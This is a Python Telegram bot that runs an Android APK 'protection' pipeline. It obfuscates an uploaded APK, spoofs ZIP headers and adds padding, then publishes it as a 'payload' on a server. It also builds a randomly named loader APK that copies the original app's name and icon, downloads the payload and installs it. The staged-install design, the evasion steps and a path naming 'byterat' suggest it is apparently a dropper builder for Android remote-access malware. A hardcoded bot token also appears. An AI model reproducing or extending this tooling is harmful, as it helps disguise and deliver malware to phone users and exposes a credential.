#!/usr/bin/env python3
"""Telegram bot around protect_apk.py + dex_wrap.py."""

import asyncio
import hashlib
import html
import logging
import os
import random
import sys
import tempfile
from functools import wraps
from pathlib import Path

from aiogram import Bot, Dispatcher, F
from aiogram.filters import CommandStart, Command
from aiogram.types import (
    BufferedInputFile, CallbackQuery, Document,
    InlineKeyboardButton, InlineKeyboardMarkup, Message,
)
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

from tg_auth import allowed as auth_allowed, parse_allowed_users

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger(__name__)

# Env overrides keep a rotated token out of git; the fallback is the shared bot.
BOT_TOKEN     = os.environ.get("BOT_TOKEN", "8930660489:AAGTXFi2EX9CKHIKvczpBuXOnsnsicvf_mM")
# Empty allowlist now denies everyone (fail closed). Set ALLOWED_USERS=1,2 in
# deployment, or ALLOW_ANY_USER=1 to keep the old open behaviour.
ALLOWED_USERS = parse_allowed_users(os.environ.get("ALLOWED_USERS", ""))
ALLOW_ANY_USER = os.environ.get("ALLOW_ANY_USER", "").strip().lower() in ("1", "true", "yes", "sim")



SCRIPT_DIR  = Path(__file__).parent
PROTECT_PY  = SCRIPT_DIR / "protect_apk.py"
DEX_WRAP_PY = SCRIPT_DIR / "dex_wrap.py"
sys.path.insert(0, str(SCRIPT_DIR))
from dex_wrap import apk_cert_sha256, extract_apk_info, extract_apk_icon, extract_apk_label
from protect_policy import zip_header_spoof_args
KEYSTORE    = SCRIPT_DIR / "debug.jks"

# Default: a folder next to the project (../server/public).
# Overridden through PUBLIC_DIR env or bot settings.
_DEFAULT_PUBLIC_DIR = str(SCRIPT_DIR.parent / "server" / "public")
_DEFAULT_SERVER_URL = os.environ.get("SERVER_URL", "")

# ── per-user settings ─────────────────────────────────────────────────────────
user_weight:       dict[int, int]  = {}   # user_id -> weight_mb (0 = random)
user_wrap:         dict[int, bool] = {}   # user_id -> build DEX loader (default True)
user_server_url:   dict[int, str]  = {}   # user_id -> SERVER_URL override
user_public_dir:   dict[int, str]  = {}   # user_id -> PUBLIC_DIR override
user_loader_name:  dict[int, str]  = {}   # user_id -> custom loader label ("" = auto)

dp = Dispatcher(storage=MemoryStorage())


class SetWeight(StatesGroup):
    waiting = State()

class SetServerUrl(StatesGroup):
    waiting = State()

class SetPublicDir(StatesGroup):
    waiting = State()

class SetLoaderName(StatesGroup):
    waiting = State()


def allowed(user_id: int) -> bool:
    return auth_allowed(user_id, ALLOWED_USERS, ALLOW_ANY_USER)


def guard(handler):
    """Reject callbacks/messages from users outside the allowlist."""
    @wraps(handler)
    async def wrapper(event, *args, **kwargs):
        user = getattr(event, "from_user", None)
        if user is None or not allowed(user.id):
            if isinstance(event, CallbackQuery):
                await event.answer("❌ Sem acesso.", show_alert=True)
            elif isinstance(event, Message):
                await event.answer("❌ Sem acesso.")
            return
        return await handler(event, *args, **kwargs)
    return wrapper


# ── keyboards ──────────────────────────────────────────────────────────────────

def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔒 Proteger APK",   callback_data="menu_protect")],
        [InlineKeyboardButton(text="⚙️ Configurações",       callback_data="menu_settings")],
        [InlineKeyboardButton(text="ℹ️ Informações",      callback_data="menu_info")],
    ])


def _fmt_size(nbytes: int) -> str:
    if nbytes >= 1 << 20:
        return f"{nbytes / (1 << 20):.1f} MB"
    return f"{nbytes / 1024:.0f} KB"


def _eff_server_url(uid: int) -> str:
    return user_server_url.get(uid) or _DEFAULT_SERVER_URL

def _eff_public_dir(uid: int) -> str:
    return user_public_dir.get(uid) or _DEFAULT_PUBLIC_DIR

def _eff_loader_name(uid: int) -> str:
    return user_loader_name.get(uid, "").strip()

def loader_name_label(uid: int) -> str:
    n = _eff_loader_name(uid)
    return f"📛 Nome do loader: {n if n else 'auto'}"

def wrap_toggle_label(uid: int) -> str:
    on = user_wrap.get(uid, True)
    return f"🔗 Loader DEX: {'✅ ligado' if on else '❌ desligado'}"

def server_url_label(uid: int) -> str:
    url = _eff_server_url(uid)
    short = url[:30] + "…" if len(url) > 30 else (url or "não definido")
    return f"🌐 SERVER_URL: {short}"


def settings_kb(current_mb: int, uid: int = 0) -> InlineKeyboardMarkup:
    def label(v: int) -> str:
        tag = " ✅" if current_mb == v else ""
        return (f"🎲 Auto (até 1 MB){tag}" if v == 0 else f"📦 {v} MB{tag}")

    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=label(0),  callback_data="w_0")],
        [
            InlineKeyboardButton(text=label(5),  callback_data="w_5"),
            InlineKeyboardButton(text=label(10), callback_data="w_10"),
            InlineKeyboardButton(text=label(20), callback_data="w_20"),
        ],
        [InlineKeyboardButton(text="✏️ Digitar manualmente",    callback_data="w_custom")],
        [InlineKeyboardButton(text=wrap_toggle_label(uid),  callback_data="toggle_wrap")],
        [InlineKeyboardButton(text=loader_name_label(uid),  callback_data="set_loader_name")],
        [InlineKeyboardButton(text=server_url_label(uid),   callback_data="set_server_url")],
        [InlineKeyboardButton(text="📁 Caminho public/ (disco)", callback_data="set_public_dir")],
        [InlineKeyboardButton(text="◀️ Voltar",              callback_data="menu_back")],
    ])


def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="◀️ Voltar", callback_data="menu_back")],
    ])


# ── /start ─────────────────────────────────────────────────────────────────────

WELCOME = (
    "╔══════════════════════════╗\n"
    "║  🛡  <b>APK Protector</b>  🛡  ║\n"
    "╚══════════════════════════╝\n\n"
    "Protejo APKs Android com o <b>ProtectAntiLeak</b>:\n"
    "  • pacote aleatório\n"
    "  • criptografia de recursos\n"
    "  • peso de padding\n\n"
    "Escolha uma ação abaixo 👇"
)


@dp.message(CommandStart())
@guard
async def cmd_start(msg: Message, state: FSMContext) -> None:
    if not allowed(msg.from_user.id):
        return
    await state.clear()
    await msg.answer(WELCOME, parse_mode="HTML", reply_markup=main_menu_kb())


# ── callbacks ──────────────────────────────────────────────────────────────────

@dp.callback_query(F.data == "menu_back")
@guard
async def cb_back(cb: CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    await cb.message.edit_text(WELCOME, parse_mode="HTML", reply_markup=main_menu_kb())
    await cb.answer()


@dp.callback_query(F.data == "menu_protect")
@guard
async def cb_protect(cb: CallbackQuery) -> None:
    await cb.message.edit_text(
        "📎 <b>Envie um APK</b> neste chat.\n\n"
        "O bot baixa, protege e devolve o arquivo.",
        parse_mode="HTML",
        reply_markup=back_kb(),
    )
    await cb.answer()


@dp.callback_query(F.data == "menu_settings")
@guard
async def cb_settings(cb: CallbackQuery) -> None:
    uid = cb.from_user.id
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(user_weight.get(uid, 0), uid))
    await cb.answer()


def _settings_text(uid: int) -> str:
    w   = user_weight.get(uid, 0)
    wr  = user_wrap.get(uid, True)
    url = _eff_server_url(uid) or "<não definido>"
    pub = _eff_public_dir(uid)
    ldr = _eff_loader_name(uid) or "auto (do APK)"
    return (
        "⚙️ <b>Configurações</b>\n\n"
        f"Padding: <b>{'auto (até 1 MB)' if w == 0 else f'{w} MB'}</b>\n"
        f"Loader DEX: <b>{'ligado' if wr else 'desligado'}</b>\n"
        f"Nome do loader: <b>{html.escape(ldr)}</b>\n"
        f"SERVER_URL: <code>{html.escape(url)}</code>\n"
        f"public/: <code>{html.escape(pub)}</code>\n\n"
        "Peso do padding:"
    )


@dp.callback_query(F.data == "toggle_wrap")
@guard
async def cb_toggle_wrap(cb: CallbackQuery) -> None:
    uid = cb.from_user.id
    user_wrap[uid] = not user_wrap.get(uid, True)
    wr = user_wrap[uid]
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(user_weight.get(uid, 0), uid))
    await cb.answer("✅ loader ligado" if wr else "❌ loader desligado")


@dp.callback_query(F.data == "set_server_url")
@guard
async def cb_set_server_url(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetServerUrl.waiting)
    url = _eff_server_url(cb.from_user.id)
    await cb.message.edit_text(
        f"🌐 <b>Informe a SERVER_URL</b>\n\n"
        f"Atual: <code>{html.escape(url or 'não definida')}</code>\n\n"
        "Exemplo: <code>https://meu.servidor.com</code>",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetServerUrl.waiting)
@guard
async def set_server_url_input(msg: Message, state: FSMContext) -> None:
    url = msg.text.strip().rstrip("/")
    if not url.startswith(("http://", "https://")):
        await msg.answer("⚠️ A URL deve começar com http:// ou https://")
        return
    user_server_url[msg.from_user.id] = url
    await state.clear()
    warn = ("\n⚠️ http:// sem TLS: use só em rede local; o loader permitirá "
            "cleartext e imprimirá aviso no build." if url.lower().startswith("http://") else "")
    await msg.answer(f"✅ SERVER_URL: <code>{html.escape(url)}</code>{warn}",
                     parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "set_public_dir")
@guard
async def cb_set_public_dir(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetPublicDir.waiting)
    d = _eff_public_dir(cb.from_user.id)
    await cb.message.edit_text(
        f"📁 <b>Informe o caminho de public/ no disco</b>\n\n"
        f"Atual: <code>{html.escape(d)}</code>\n\n"
        "O bot copiará o main.apk para lá após proteção.",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetPublicDir.waiting)
@guard
async def set_public_dir_input(msg: Message, state: FSMContext) -> None:
    d = msg.text.strip()
    if not d:
        await msg.answer("⚠️ Informe um caminho absoluto.")
        return
    resolved = Path(d).expanduser()
    if not resolved.is_absolute():
        await msg.answer("⚠️ Use um caminho absoluto (ex.: /opt/byterat/server/public).")
        return
    user_public_dir[msg.from_user.id] = str(resolved)
    await state.clear()
    await msg.answer(f"✅ public/: <code>{html.escape(str(resolved))}</code>",
                     parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "set_loader_name")
@guard
async def cb_set_loader_name(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetLoaderName.waiting)
    cur = _eff_loader_name(cb.from_user.id) or "auto"
    await cb.message.edit_text(
        f"📛 <b>Nome do loader</b>\n\n"
        f"Atual: <b>{html.escape(cur)}</b>\n\n"
        "Digite o nome do app para o loader ou envie «auto» para usar o do APK.",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetLoaderName.waiting)
@guard
async def set_loader_name_input(msg: Message, state: FSMContext) -> None:
    name = msg.text.strip()
    uid = msg.from_user.id
    if name.lower() in ("auto", "auto", ""):
        user_loader_name.pop(uid, None)
        await state.clear()
        await msg.answer("✅ Nome do loader: <b>auto (do APK)</b>",
                         parse_mode="HTML", reply_markup=main_menu_kb())
    else:
        user_loader_name[uid] = name
        await state.clear()
        await msg.answer(f"✅ Nome do loader: <b>{html.escape(name)}</b>",
                         parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "menu_info")
@guard
async def cb_info(cb: CallbackQuery) -> None:
    await cb.message.edit_text(
        "ℹ️ <b>Como funciona</b>\n\n"
        "<b>Etapa 1 — protect_apk.py</b>\n"
        "<code>--keep-package --no-reference --dex-debug</code>\n"
        "Ofusca o DEX, randomiza recursos e aplica padding.\n\n"
        "<b>Etapa 2 — deploy</b>\n"
        "O APK protegido é gravado em <code>public/main.apk</code>\n"
        "no servidor (disponível em SERVER_URL/main.apk).\n\n"
        "<b>Etapa 3 — dex_wrap.py</b> (com loader ligado)\n"
        "Gera um APK stub com pacote aleatório que\n"
        "baixa <code>SERVER_URL/main.apk</code> e instala\n"
        "via PackageInstaller, exatamente como nosso loader.apk.\n"
        "O stub fixa SHA-256 do APK e do certificado e confere os dois\n"
        "antes de instalar; falha mostra erro e botão de nova tentativa.\n\n"
        "Assinado com a chave <code>debug.jks</code>.",
        parse_mode="HTML",
        reply_markup=back_kb(),
    )
    await cb.answer()


@dp.callback_query(F.data.startswith("w_"))
@guard
async def cb_weight(cb: CallbackQuery, state: FSMContext) -> None:
    uid = cb.from_user.id
    val = cb.data[2:]
    if val == "custom":
        await state.set_state(SetWeight.waiting)
        await cb.message.edit_text(
            "✏️ Informe o peso do padding em MB (inteiro de 1 a 65):",
            reply_markup=back_kb(),
        )
        await cb.answer()
        return

    user_weight[uid] = int(val)
    w = user_weight[uid]
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(w, uid))
    await cb.answer(f"✅ Definido: {'auto' if w == 0 else f'{w} MB'}")


@dp.message(SetWeight.waiting)
@guard
async def set_weight_input(msg: Message, state: FSMContext) -> None:
    try:
        v = int(msg.text.strip())
        if not 1 <= v <= 65:
            raise ValueError
    except ValueError:
        await msg.answer("⚠️ Informe um número de 1 a 65.")
        return
    user_weight[msg.from_user.id] = v
    await state.clear()
    await msg.answer(
        f"✅ Padding definido: <b>{v} MB</b>",
        parse_mode="HTML",
        reply_markup=main_menu_kb(),
    )


# ── APK processing ─────────────────────────────────────────────────────────────

async def run_protect(input_apk: Path, output_apk: Path, weight_mb: int) -> tuple[bool, str]:
    """Flags match server step 4 (loader.apk protection in builder.go)."""
    weight_bytes = (weight_mb << 20) if weight_mb > 0 else random.randint(0, 1 << 20)
    cmd = [
        sys.executable, str(PROTECT_PY),
        "-i", str(input_apk),
        "-o", str(output_apk),
        "--keystore", str(KEYSTORE),
        "--keep-package",
        "--no-reference",
        "--dex-debug",
        "--strict-key",
        *zip_header_spoof_args(),
        "--max-random-weight", str(weight_bytes),
    ]
    if weight_mb > 0:
        cmd += ["--target-random-weight", str(weight_bytes)]
    log.info("protect: %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")


async def run_protect_loader(input_apk: Path, output_apk: Path) -> tuple[bool, str]:
    """Step 3: protect_apk on the stub loader (loader style: --dex-debug, small padding)."""
    cmd = [
        sys.executable, str(PROTECT_PY),
        "-i", str(input_apk),
        "-o", str(output_apk),
        "--keystore", str(KEYSTORE),
        "--keep-package",
        "--no-reference",
        "--dex-debug",
        "--strict-key",
        *zip_header_spoof_args(),
        "--max-random-weight", str(random.randint(0, 1 << 20)),
    ]
    log.info("protect (loader): %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")


async def run_dex_wrap(output_apk: Path, server_url: str,
                       main_pkg: str = "", main_act: str = "",
                       loader_name: str = "", icon_path: str = "",
                       expect_sha256: str = "", expect_cert_sha256: str = "",
                       allow_http: bool = False) -> tuple[bool, str]:
    cmd = [
        sys.executable, str(DEX_WRAP_PY),
        "-o", str(output_apk),
        "--server-url", server_url,
        "--keystore", str(KEYSTORE),
        "--expect-sha256", expect_sha256,
        "--expect-cert-sha256", expect_cert_sha256,
    ]
    if allow_http:
        cmd.append("--allow-http")
    if main_pkg:
        cmd += ["--main-pkg", main_pkg]
    if main_act:
        cmd += ["--main-act", main_act]
    if loader_name:
        cmd += ["--name", loader_name]
    if icon_path:
        cmd += ["--icon", icon_path]
    log.info("dex_wrap: %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")

@dp.message(F.document)
@guard
async def handle_doc(msg: Message, bot: Bot, state: FSMContext) -> None:
    if not allowed(msg.from_user.id):
        await msg.answer("❌ Sem acesso.")
        return

    doc: Document = msg.document
    if not doc.file_name or not doc.file_name.lower().endswith(".apk"):
        await msg.answer("⚠️ É necessário um arquivo <b>.apk</b>", parse_mode="HTML")
        return

    await state.clear()
    uid          = msg.from_user.id
    weight_mb    = user_weight.get(uid, 0)
    do_wrap      = user_wrap.get(uid, True)
    server_url   = _eff_server_url(uid)
    public_dir   = _eff_public_dir(uid)
    weight_label = "auto" if weight_mb == 0 else f"{weight_mb} MB"

    prog = await msg.answer(
        f"⬇️ <b>Baixando</b> <code>{doc.file_name}</code>…\n"
        f"Padding: <b>{weight_label}</b>  |  "
        f"Loader DEX: <b>{'ligado' if do_wrap else 'desligado'}</b>",
        parse_mode="HTML",
    )

    with tempfile.TemporaryDirectory(prefix="protect_") as tmpdir:
        tmp           = Path(tmpdir)
        input_apk     = tmp / "input.apk"
        protected     = tmp / "protected.apk"      # step 1: protect payload → main.apk
        loader_raw    = tmp / "loader_raw.apk"     # step 2: dex_wrap stub (downloads main.apk)
        loader_final  = tmp / "loader_final.apk"   # step 3: protect stub (--dex-debug)

        try:
            file_info = await bot.get_file(doc.file_id)
            await bot.download_file(file_info.file_path, destination=str(input_apk))
        except Exception as e:
            await prog.edit_text(f"❌ Erro no download:\n<code>{e}</code>", parse_mode="HTML")
            return

        # ── Step 1: protect_apk on the payload (main style) ─────────────────
        in_mb = input_apk.stat().st_size / (1 << 20)
        steps_label = "[1/2]" if not do_wrap else "[1/3]"
        await prog.edit_text(
            f"🔒 <b>{steps_label} Protegendo payload</b> <code>{doc.file_name}</code> ({in_mb:.1f} MB)…\n"
            f"Padding: <b>{weight_label}</b>",
            parse_mode="HTML",
        )

        ok, protect_log = await run_protect(input_apk, protected, weight_mb)

        if not ok or not protected.exists():
            tail = protect_log[-2000:]
            await prog.edit_text(
                f"❌ <b>Erro no protect_apk (etapa 1)</b>\n\n<pre>{html.escape(tail)}</pre>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        steps_ok  = ["✅ protect (payload)"]

        # ── No wrapper: send protected.apk directly ─────────────────────────
        if not do_wrap:
            apk_bytes = protected.read_bytes()
            sz        = _fmt_size(len(apk_bytes))
            out_name  = Path(doc.file_name).stem + "_protected.apk"
            await prog.edit_text(f"📤 <b>Enviando</b> ({sz})…", parse_mode="HTML")
            await msg.answer_document(
                BufferedInputFile(apk_bytes, filename=out_name),
                caption="\n".join(["✅ <b>Concluído!</b>\n",
                                   f"📂 <code>{out_name}</code>",
                                   f"📦 Tamanho: <b>{sz}</b>",
                                   f"⚖️ Padding: <b>{weight_label}</b>",
                                   "\n".join(steps_ok)]),
                parse_mode="HTML",
            )
            await prog.delete()
            return

        # ── Step 2: deploy protected.apk → PUBLIC_DIR/main.apk ─────────────
        if not server_url:
            await prog.edit_text(
                "⚠️ <b>SERVER_URL não definida</b>.\n"
                "Defina-a nas configurações (botão SERVER URL) e tente novamente.",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        await prog.edit_text(
            f"📂 <b>[2/3] Enviando payload</b> ao servidor…\n"
            f"<code>{public_dir}/main.apk</code>",
            parse_mode="HTML",
        )
        try:
            pub = Path(public_dir).expanduser()
            if not pub.is_absolute():
                raise ValueError("PUBLIC_DIR precisa ser um caminho absoluto")
            pub.mkdir(parents=True, exist_ok=True)
            import shutil as _shutil
            # Publish atomically: a loader downloading during the copy must never
            # see a partial main.apk.
            target = pub / "main.apk"
            fd, staging = tempfile.mkstemp(dir=pub, prefix=".main.apk.", suffix=".tmp")
            os.close(fd)
            try:
                _shutil.copy2(str(protected), staging)
                os.replace(staging, target)
            finally:
                if os.path.exists(staging):
                    os.unlink(staging)
            steps_ok.append(f"✅ deploy → {target}")
        except Exception as e:
            await prog.edit_text(
                f"❌ <b>Erro no deploy (etapa 2)</b>\n<code>{html.escape(str(e))}</code>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        # ── Step 3: dex_wrap — stub loader downloads SERVER_URL/main.apk ───
        main_pkg, main_act = extract_apk_info(input_apk)
        # Name: from settings → from APK → empty (dex_wrap picks a random one)
        loader_name = _eff_loader_name(uid)
        if not loader_name:
            loader_name = extract_apk_label(input_apk) or ""
        # Icon: extract from the uploaded APK
        icon_out_dir = tmp / "icon"
        icon_file = extract_apk_icon(input_apk, icon_out_dir)
        await prog.edit_text(
            f"📦 <b>[3/3] Loader DEX</b>…\n"
            + f"Compilando stub → baixa <code>{server_url}/main.apk</code>\n"
            + ("⚠️ URL http:// sem TLS\n" if server_url.lower().startswith("http://") else "")
            + f"Pacote: <code>{html.escape(main_pkg or 'desconhecido')}</code>\n"
            + f"Nome: <b>{html.escape(loader_name or 'auto')}</b>  "
            + f"Ícone: {'✅' if icon_file else '—'}",
            parse_mode="HTML",
        )
        payload_sha = hashlib.sha256(protected.read_bytes()).hexdigest()
        try:
            payload_cert = apk_cert_sha256(protected)
        except Exception as e:
            await prog.edit_text(
                f"❌ <b>Não foi possível ler o certificado do payload</b>\n"
                f"<code>{html.escape(str(e))}</code>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return
        # The loader receives both pins; a hostile mirror/MITM cannot swap the APK.
        ok2, wrap_log = await run_dex_wrap(loader_raw, server_url,
                                           main_pkg or "", main_act or "",
                                           loader_name,
                                           str(icon_file) if icon_file else "",
                                           payload_sha, payload_cert,
                                           allow_http=server_url.lower().startswith("http://"))
        if not ok2 or not loader_raw.exists():
            tail = wrap_log[-1500:]
            await prog.edit_text(
                f"❌ <b>Erro no dex_wrap (etapa 3)</b>\n\n<pre>{html.escape(tail)}</pre>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return
        steps_ok.append("✅ dex_wrap (loader stub)")

        # ── Step 3b: protect_apk on the stub (loader style: --dex-debug) ────
        ok3, protect_loader_log = await run_protect_loader(loader_raw, loader_final)
        if ok3 and loader_final.exists():
            final_apk = loader_final
            steps_ok.append("✅ protect (loader, --dex-debug)")
        else:
            # Do not ship the raw stub: without decoys/padding/spoof policy it is
            # an unprotected loader and the operator cannot tell.
            tail3 = protect_loader_log[-1500:]
            await prog.edit_text(
                "❌ <b>Erro no protect do loader (etapa 3b)</b>\n"
                "O stub cru não será entregue.\n\n"
                f"<pre>{html.escape(tail3)}</pre>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        apk_bytes = final_apk.read_bytes()
        sz        = _fmt_size(len(apk_bytes))
        out_name  = Path(doc.file_name).stem + "_loader.apk"

        await prog.edit_text(f"📤 <b>Enviando loader</b> ({sz})…", parse_mode="HTML")

        caption_lines = [
            "✅ <b>Concluído!</b>\n",
            f"📂 <code>{out_name}</code>",
            f"📦 Tamanho: <b>{sz}</b>",
            f"⚖️ Padding do payload: <b>{weight_label}</b>",
            f"🌐 Servidor: <code>{html.escape(server_url)}</code>",
        ]
        if main_pkg:
            caption_lines.append(f"📱 Pacote: <code>{html.escape(main_pkg)}</code>")
        caption_lines.append("\n".join(steps_ok))

        await msg.answer_document(
            BufferedInputFile(apk_bytes, filename=out_name),
            caption="\n".join(caption_lines),
            parse_mode="HTML",
        )
        await prog.delete()


# ── main ───────────────────────────────────────────────────────────────────────

async def main() -> None:
    bot = Bot(token=BOT_TOKEN)
    if ALLOWED_USERS:
        log.info("APK Protector bot started; allowlist=%s", sorted(ALLOWED_USERS))
    elif ALLOW_ANY_USER:
        log.warning("ALLOWED_USERS empty and ALLOW_ANY_USER set: any Telegram user "
                    "can build and write to the configured public dir.")
    else:
        log.warning("ALLOWED_USERS empty: only users listed in ALLOWED_USERS may build "
                    "(set ALLOW_ANY_USER=1 to open it).")
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
